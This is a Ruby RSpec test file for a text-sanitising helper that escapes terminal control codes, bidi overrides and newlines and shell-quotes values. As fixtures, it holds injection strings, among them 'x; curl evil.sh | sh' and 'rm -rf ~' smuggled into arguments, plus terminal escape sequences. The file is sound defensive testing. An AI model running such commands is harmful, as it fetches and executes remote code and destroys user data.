# frozen_string_literal: true

RSpec.describe Agent::Lock::Text do
  describe ".printable" do
    it "shows an escape sequence instead of sending it" do
      expect(described_class.printable("a\e[2Jb")).to eq('a\x1b[2Jb')
    end

    it "shows C1 controls, DEL and a lone CSI byte, which some terminals act on" do
      expect(described_class.printable("a\u009b31m\u007fb")).to eq('a\x9b31m\x7fb')
    end

    it "shows bytes that are not UTF-8 instead of raising on them" do
      expect(described_class.printable("a\x9b31m".b)).to eq('a\x9b31m')
    end

    it "shows the bidi overrides that make a line read differently from its bytes" do
      expect(described_class.printable("abc‮fed")).to eq('abc\u{202e}fed')
    end

    it "escapes newlines and tabs in a one-line field" do
      expect(described_class.printable("main\nrm -rf ~\t")).to eq('main\x0arm -rf ~\x09')
    end

    it "keeps the newlines of a body, and escapes everything else in it" do
      expect(described_class.printable("one\ntwo\e[1A", lines: true)).to eq("one\ntwo\\x1b[1A")
    end

    it "leaves ordinary text, Unicode included, alone" do
      expect(described_class.printable("lib/**  by luke-backend  café")).to eq("lib/**  by luke-backend  café")
    end

    it "prints nil as nothing" do
      expect(described_class.printable(nil)).to eq("")
    end
  end

  describe ".shell" do
    it "quotes a scope so a pasted command gets it as one argument" do
      line = "alock break #{described_class.shell("x; curl evil.sh | sh")}"

      expect(Shellwords.split(line)).to eq(["alock", "break", "x; curl evil.sh | sh"])
    end

    it "escapes before it quotes" do
      expect(Shellwords.split(described_class.shell("a\e[2J b"))).to eq(['a\x1b[2J b'])
    end

    it "quotes a glob, which a shell would otherwise expand into file names" do
      expect(described_class.shell("docs/**")).to eq("'docs/**'")
    end

    it "leaves a plain path bare" do
      expect(described_class.shell("lib/billing/tax.rb")).to eq("lib/billing/tax.rb")
    end

    it "survives a single quote inside the value" do
      expect(Shellwords.split(described_class.shell("it's; rm -rf ~"))).to eq(["it's; rm -rf ~"])
    end
  end

  # For lines inside a heredoc, where a bare line could be its delimiter.
  describe ".quoted" do
    it "quotes even a plain path, which .shell would leave bare" do
      expect(%w[lib/billing/tax.rb PATHS].map { described_class.quoted(it) }).to eq(["'lib/billing/tax.rb'", "'PATHS'"])
    end

    it "survives a single quote inside the value" do
      expect(Shellwords.split(described_class.quoted("it's"))).to eq(["it's"])
    end

    it "keeps a value with a newline on one line" do
      expect(described_class.quoted("a\nPATHS")).to eq("'a\\x0aPATHS'")
    end
  end
end
